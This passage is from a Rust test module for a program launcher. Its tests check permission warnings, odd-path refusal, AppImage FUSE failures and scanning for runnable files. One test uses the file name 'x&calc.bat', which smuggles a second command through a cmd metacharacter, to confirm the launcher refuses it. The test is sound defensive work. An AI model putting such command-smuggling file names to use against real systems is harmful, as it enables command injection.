        // With the sticky bit others cannot rename mine/: the start is allowed.
        std::fs::set_permissions(&top, std::fs::Permissions::from_mode(0o1777)).unwrap();
        assert!(!inspect(&p).unwrap().warnings.contains(&"othersCanChange"));
        std::fs::set_permissions(&top, std::fs::Permissions::from_mode(0o755)).unwrap();
        assert!(!inspect(&p).unwrap().warnings.contains(&"othersCanChange"));
        let _ = std::fs::remove_dir_all(&top);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn odd_paths_are_refused() {
        use std::os::unix::ffi::OsStrExt;
        let dir = tmp("x.sh", b"#!/bin/sh\n").parent().unwrap().to_path_buf();
        let bad = dir.join(std::ffi::OsStr::from_bytes(b"caf\xe9.sh"));
        std::fs::write(&bad, b"#!/bin/sh\necho\n").unwrap();
        assert!(inspect(&bad).unwrap_err().contains("UTF-8"));
        assert!(inspect(Path::new("/proc/self/status"))
            .unwrap_err()
            .contains("/proc"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn appimage_failure_is_reported() {
        // A "program" that exits at once with an error looks like a broken AppImage.
        let p = tmp(
            "broken.AppImage",
            b"#!/bin/sh\necho 'fuse: failed to exec fusermount' >&2\nexit 127\n",
        );
        make_executable(&p).unwrap();
        let as_appimage = |p: &Path| Info {
            kind: Kind::AppImage,
            ..inspect(p).unwrap()
        };
        let err = spawn_direct(&as_appimage(&p)).unwrap_err();
        assert!(err.contains("FUSE"), "{err}");
        let ok = tmp("fine.AppImage", b"#!/bin/sh\nsleep 3\n");
        make_executable(&ok).unwrap();
        assert!(spawn_direct(&as_appimage(&ok)).is_ok());
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
        let _ = std::fs::remove_dir_all(ok.parent().unwrap());
    }

    #[test]
    fn windows_scripts_refuse_cmd_metacharacters() {
        let info = Info {
            path: PathBuf::from(r"C:\Users\a\Downloads\x&calc.bat"),
            name: "x&calc.bat".into(),
            size: 1,
            kind: Kind::WinScript,
            executable: true,
            shebang: None,
            preview: None,
            sha256: String::new(),
            warnings: vec![],
        };
        assert!(bad_cmd_chars(&info.path));
        if cfg!(windows) {
            assert!(plan(&info).is_err());
        } else {
            assert!(plan(&info).is_err(), "unsupported on this platform");
        }
    }

    #[test]
    fn scan_finds_runnable_files_newest_first() {
        let dir = std::env::temp_dir().join(format!("appmenu-scan-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir);
        let names: &[&str] = if cfg!(windows) {
            &["a.exe", "b.ps1", "c.txt"]
        } else {
            &["a.AppImage", "b.sh", "c.txt"]
        };
        for n in names {
            std::fs::write(dir.join(n), b"x").unwrap();
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        let found = scan(std::slice::from_ref(&dir), 10);
        assert_eq!(found.len(), 2);
        assert!(found[0].0.ends_with(names[1]));
        assert_eq!(scan(std::slice::from_ref(&dir), 1).len(), 1);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
